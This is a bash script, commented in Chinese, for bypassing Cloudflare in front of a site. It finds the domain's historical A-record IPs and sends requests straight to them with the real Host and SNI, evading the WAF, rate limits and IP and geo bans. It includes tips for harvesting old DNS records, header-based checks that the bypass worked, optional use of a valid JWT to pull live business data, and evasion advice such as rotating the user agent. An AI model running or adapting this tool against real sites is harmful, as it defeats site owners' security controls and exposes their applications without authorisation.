#!/usr/bin/env bash
# 用途：Cloudflare 前置站点的「遗留 A 记录」绕过
#   域名迁到 Cloudflare 后，迁移前的旧 A 记录（本例已转阿里云 ESA）仍承载该域名的虚拟主机，
#   以 Host+SNI=真实域名 直连旧 IP 即可完全绕开 CF 的 WAF / 限速 / 地域封禁 / IP 封禁，
#   直接到达业务应用层（ESA + acw_tc WAF 之后，但不是裸源站）。
#
# 前置条件
#   1. 目标域名当前解析在 Cloudflare（对 API 类请求常直接 403 Challenge/Attention Required）。
#   2. 能拿到该域名迁移前的历史 A 记录：ip138 历史解析页、viewdns.info、securitytrails、
#      crt.sh + 老快照都行。判据是「历史记录里那些 IP 现在是否还认这个 Host」。
#   3. 一个有效凭据（可选）。只要证明 vhost 存在，无凭据返回应用层 401 就够。
#
# 关键坑（每条都实际踩过）
#   * 必须 --noproxy '*'：本机若有规则型代理（Clash/v2ray），它会按 Host 分流，
#     你看到的是 CF 的结果，会得出「旧 IP 无效」的假阴性。
#   * --resolve 的端口必须与 URL 端口一致（URL 是 https:// 就要写 :443），
#     否则 curl 静默回落到真实 DNS，打的还是 CF。
#   * 用「域名 + --resolve 绑 IP」而不是直接打 https://IP：TLS SNI 必须是真实域名，
#     否则可能落到默认 vhost / 证书不匹配。
#   * 判据不是看状态码 200，而是看响应头里有没有 CF 头、有没有 ESA 头。

set -u
DOMAIN="${DOMAIN:-api.example.com}"
LEGACY_IPS="${LEGACY_IPS:-203.0.113.10 203.0.113.11}"   # 历史 A 记录候选
API_PATH="${API_PATH:-/api/performance}"
METHOD="${METHOD:-POST}"
BODY="${BODY:-{\}}"
JWT="${JWT:-}"          # 留空 = 只做无凭据探活
CF_IP="${CF_IP:-}"      # 可选：CF 边缘 IP，用于阴性对照

UA="${UA:-Mozilla/5.0}"

req() { # $1=ip  $2=extra-header
  curl -sk --noproxy '*' --resolve "${DOMAIN}:443:$1" \
       -X "$METHOD" -H "Host: ${DOMAIN}" -H "User-Agent: ${UA}" \
       -H 'Content-Type: application/json' ${2:+-H "$2"} \
       -d "$BODY" -D - "https://${DOMAIN}${API_PATH}" -o /tmp/body.$$ \
       -w "\n--- %{http_code} %{size_download}B ip=$1\n" 2>&1
  echo "[body] $(head -c 400 /tmp/body.$$)"; echo
}

echo "=== 1) 无凭据探活：应用层 401/403 JSON = vhost 命中（CF 会返回 HTML 403）==="
for ip in $LEGACY_IPS; do req "$ip" ""; done

if [ -n "$JWT" ]; then
  echo "=== 2) 带有效 JWT：应返回业务 200 + 真实数据 ==="
  for ip in $LEGACY_IPS; do req "$ip" "Authorization: Bearer ${JWT}"; done
fi

if [ -n "$CF_IP" ]; then
  echo "=== 3) 阴性对照：同一请求打 CF 边缘，应为 403 + cf-ray ==="
  req "$CF_IP" "${JWT:+Authorization: Bearer ${JWT}}"
fi

# 判据（全部成立才算「绕过成立」）
#   A. 旧 IP 响应头出现 server: ESA / via: ens-cache*.l2*.hk*. 之类 / eagleid / set-cookie: acw_tc，
#      且【完全没有】cf-ray / cf-cache-status / server: cloudflare。
#   B. 无 token 时是应用层 JSON（如 {"code":401,"error":"UNAUTHORIZED"}），
#      不是 CF 的 403 HTML、不是 530、不是默认站/证书错误 —— 说明打到了真实 vhost。
#   C. 带 token 时 200 且返回与凭据主体一致的实时业务数据；
#      x-site-cache-status: DYNAMIC 可排除「命中了缓存假象」。
#   D. 对照 CF 边缘同请求 403 + cf-ray：证明绕过的确有意义（不是 CF 本来就放行）。
#
# 常见失败原因
#   - 旧 IP 已下线/已撤 vhost → 000 超时、530、或默认站页面（换下一个历史 IP）。
#   - 忘了 --noproxy '*' → 拿到 CF 的 403，误判为失败。
#   - --resolve 端口写错 → 打到真实 DNS（CF），同样是假阴性。
#   - 只测 443：部分旧节点只承载 :80，加测 http 面。
#   - 该 IP 上只挂了 www 静态站、没挂 api 子域 → 换历史记录里对应 api/子域的 IP 再试。
#   - 被 acw_tc WAF 拦：换 UA / 降频；这一层不能靠本方法绕过。
